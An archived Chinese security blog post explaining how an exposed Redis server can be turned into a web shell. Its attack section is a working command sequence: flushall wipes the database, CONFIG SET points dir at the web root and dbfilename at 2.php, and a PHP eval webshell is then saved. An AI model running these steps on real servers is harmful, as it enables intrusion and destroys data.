---
title: Learn Redis & Getshell via Redis
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/Linux/153.html
published_at: '2016-07-16'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- hexo
- hexo-theme
- hexo-blog
- redis
- redis getshell
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:20e50ca98cc6b072b35e27b068619dd2dfcbc727de671b6e2193220450a7a4e9
---

> **原文标题**：Learn Redis & Getshell via Redis
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/Linux/153.html>
> **发布日期**：2016-07-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

redis是一个NoSQL数据库，也就是非关系型数据库（MySQL是关系型数据库），是一个基于内存，的key-value型数据库，当然他也可以保存到硬盘达到持久型。

因为看各位师傅都在发关于`redis`相关的东西，企业中用的也不少，所以简单研究一下redis的用法以及用它来getshell。

## 安装redis

在Ubuntu下安装redis

```
sudo apt-get install redis-server
```

在mac下安装redis

```
brew install redis
```

## redis基础

要研究redis来getshell，首先得明显redis的基础运行流程。

可以来看这篇文章：<http://www.runoob.com/redis/redis-tutorial.html>

我花了两天时间把这篇文章看完了，其中也大概明白了如何利用redis来getshell。

## 利用redis来getshell

getshell的原理是通过配置数据库文件目录和地址，然后写入数据库一句话，最终getshell。

在[这篇文章](http://www.runoob.com/redis/redis-conf.html)里面，详细讲解了redis的配置。

可以看到其中有`dbfilename`，可以用来指定本地数据库文件名，默认是`dump.rdb`。

而`dir`配置可以指定本地数据库存放目录，把这两点结合起来，我们再往数据库中写入脚本木马，即可达到getshell的效果。

首先我们使用`redis-cli`连接redis：

```
redis-cli -h 192.168.0.16 -p 6379
```

随后为了让我们写入的数据可以在数据库文件靠前一点，可以先执行`flushall`。

flushall会清空数据库的所有内容……，各位客官慎用。

不过好在之前看到jaychou师傅发了一个[善待Redis，远离flushall](http://www.joychou.org/index.php/web/Redis-security.html)，大家可以学习学习，我这个大家当做科普就好。

flushall以后，我们来设置数据库目录：

```
CONFIG SET dir /var/www/html/
```

然后设置文件名：

```
CONFIG SET dbfilename 2.php
```

随后将脚本密码写入数据库：

```
set webshell "<?php @eval($_POST['k']) ?>"
```

最终执行`save`保存到数据库文件：

```
save
```

然后看web目录下，shell已然躺在里面：

![1487498920](./images/01.webp)

## 最后总得说点什么

redis getshell不算什么新技术，然而我现在才开始研究，感觉自己真是菜鸡，希望师傅们多带带我。
